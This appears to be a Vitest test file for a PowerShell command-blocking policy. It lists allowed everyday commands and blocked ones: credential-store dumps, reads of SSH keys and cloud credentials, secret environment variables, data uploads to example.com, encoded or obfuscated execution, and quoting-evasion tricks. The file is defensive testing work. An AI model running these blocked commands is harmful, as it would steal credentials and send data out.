import { describe, expect, it } from "vitest";
import { inspectPowerShellCommand } from "./command-policy.js";
import type { PowerShellBlockCategory } from "./types.js";

describe("PowerShell command policy: allowed everyday commands (CC-PSRUN-04)", () => {
  it.each([
    "Get-Date",
    "Write-Output 'こんにちは'",
    "Get-ChildItem",
    "dir E:\\Document\\Ars",
    "Get-Process | Where-Object { $_.Name -like '*node*' }",
    "Get-Service | Select-Object -First 5",
    "Get-NetTCPConnection -State Listen | Sort-Object LocalPort",
    "git -C E:\\Document\\Ars\\Concordia log --oneline -5",
    "git status",
    "npm test",
    "Get-Content .\\README.md -TotalCount 20",
    "Get-Content logs\\concordia.log -Tail 50",
    "$env:PATH -split ';'",
    "Write-Output ${env:ProgramFiles(x86)}",
    "$table.GetEnumerator() | ForEach-Object { $_.Key }",
    "$result.Environment",
    "ipconfig /all",
    "net user",
    "Invoke-RestMethod http://127.0.0.1:11111/health",
    "& 'C:\\Program Files\\Git\\bin\\git.exe' --version",
    ".\\scripts\\report.ps1 -Verbose",
    "Select-String -Path *.log -Pattern 'ERROR'",
    "[Environment]::GetEnvironmentVariable('PATH')",
  ])("allows %s", (command) => {
    expect(inspectPowerShellCommand(command)).toEqual({ allowed: true, categories: [] });
  });
});

describe("PowerShell command policy: blocked commands (CC-PSRUN-04)", () => {
  const cases: Array<[PowerShellBlockCategory, string]> = [
    ["credential_prompt", "Get-Credential"],
    ["credential_prompt", "$p = Read-Host -AsSecureString"],
    ["credential_prompt", "Invoke-WebRequest http://x -Credential $c"],
    ["credential_prompt", "runas /user:admin cmd.exe"],
    ["credential_prompt", "net use \\\\srv\\share pass123 /user:admin"],
    ["credential_prompt", "net user alice Passw0rd!"],
    ["secret_conversion", "ConvertFrom-SecureString $s"],
    ["secret_conversion", "ConvertTo-SecureString 'abc' -AsPlainText -Force"],
    ["secret_conversion", "[Runtime.InteropServices.Marshal]::SecureStringToBSTR($s)"],
    ["secret_conversion", "$c.GetNetworkCredential().Password"],
    ["credential_store", "cmdkey /list"],
    ["credential_store", "vaultcmd /listcreds:'Windows Credentials'"],
    ["credential_store", "Get-StoredCredential -Target x"],
    ["credential_store", "[Windows.Security.Credentials.PasswordVault]::new().RetrieveAll()"],
    ["credential_store", "Get-Secret -Name api"],
    ["credential_store", "Get-Clipboard"],
    ["credential_store", "git credential fill"],
    ["credential_store", "gh auth token"],
    ["credential_store", "az account get-access-token"],
    ["credential_store", "gcloud auth print-access-token"],
    ["credential_store", "netsh wlan show profile name=home key=clear"],
    ["credential_store", "reg save HKLM\\SAM sam.hiv"],
    ["credential_store", "Import-Clixml .\\cred.xml"],
    ["secret_file", "Get-Content .env"],
    ["secret_file", "Get-Content E:\\Document\\Ars\\Concordia\\.env.local"],
    ["secret_file", "type server.pem"],
    ["secret_file", "Get-Content .\\certs\\server.key"],
    ["secret_file", "cat $HOME\\.ssh\\id_rsa"],
    ["secret_file", "Get-Content ~/.ssh/config"],
    ["secret_file", "Get-Content .spawn.token"],
    ["secret_file", "Get-Content data\\config.enc"],
    ["secret_file", "Get-Content concordia.secret.key"],
    ["secret_file", "Get-ChildItem E:\\Document\\Ars\\Excubitor\\Vault"],
    ["secret_file", "Get-Content $env:USERPROFILE\\.aws\\credentials"],
    ["secret_file", "Get-Content ~\\.claude\\.credentials.json"],
    ["secret_file", "Get-Content (Get-PSReadLineOption).HistorySavePath"],
    ["secret_file", "Get-ChildItem -Recurse | Select-String -Pattern 'password'"],
    ["secret_file", "Get-Content *"],
    ["secret_file", "Get-Content .e*"],
    ["secret_file", "Get-Content *token*"],
    ["secret_env", "$env:DISCORD_BOT_TOKEN"],
    ["secret_env", "Write-Output $env:CONCORDIA_SECRET_KEY"],
    ["secret_env", "${env:DB_PASSWORD}"],
    ["secret_env", "Get-ChildItem Env:"],
    ["secret_env", "gci env:"],
    ["secret_env", "Get-Content env:API_KEY"],
    ["secret_env", "[Environment]::GetEnvironmentVariables()"],
    ["secret_env", "[Environment]::GetEnvironmentVariable('GITHUB_TOKEN')"],
    ["secret_env", "[Environment]::GetEnvironmentVariable($name)"],
    ["external_transfer", "Get-Content report.txt | Invoke-WebRequest -Method Post -Uri https://example.com"],
    ["external_transfer", "Invoke-RestMethod https://example.com -Method Post -InFile data.zip"],
    ["external_transfer", "curl.exe -d @notes.txt https://example.com"],
    ["external_transfer", "Copy-Item report.txt \\\\fileserver\\drop\\"],
    ["external_transfer", "scp report.txt user@host:/tmp/; Get-Content report.txt"],
    ["uninspectable", "Invoke-Expression $cmd"],
    ["uninspectable", "iex (Get-Date)"],
    ["uninspectable", "powershell -EncodedCommand RwBlAHQALQBEAGEAdABlAA=="],
    ["uninspectable", "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x))"],
    ["uninspectable", "& ([ScriptBlock]::Create($text))"],
    ["uninspectable", "& $command"],
    ["uninspectable", ". ('Get-' + $name)"],
    ["uninspectable", "cmd /c set"],
    ["uninspectable", "wsl cat /etc/passwd"],
    ["uninspectable", "Add-Type -TypeDefinition $code"],
    ["uninspectable", "[char]71 + [char]101"],
    ["uninspectable", "node -e \"console.log(process.env)\""],
  ];

  it.each(cases)("blocks %s: %s", (category, command) => {
    const result = inspectPowerShellCommand(command);
    expect(result.allowed).toBe(false);
    expect(result.categories).toContain(category);
  });

  it.each([
    "Get-Cred`ential",
    "& 'Get-Cred' + 'ential'",
    "Get-Content '.e' + 'nv'",
    "Get-Content .e''nv",
    "GET-CREDENTIAL",
  ])("sees through quoting tricks: %s", (command) => {
    expect(inspectPowerShellCommand(command).allowed).toBe(false);
  });

  it("returns only categories, never the matched text", () => {
    const result = inspectPowerShellCommand("ConvertTo-SecureString 'hunter2-very-secret' -AsPlainText");
    expect(JSON.stringify(result)).not.toContain("hunter2");
  });
});
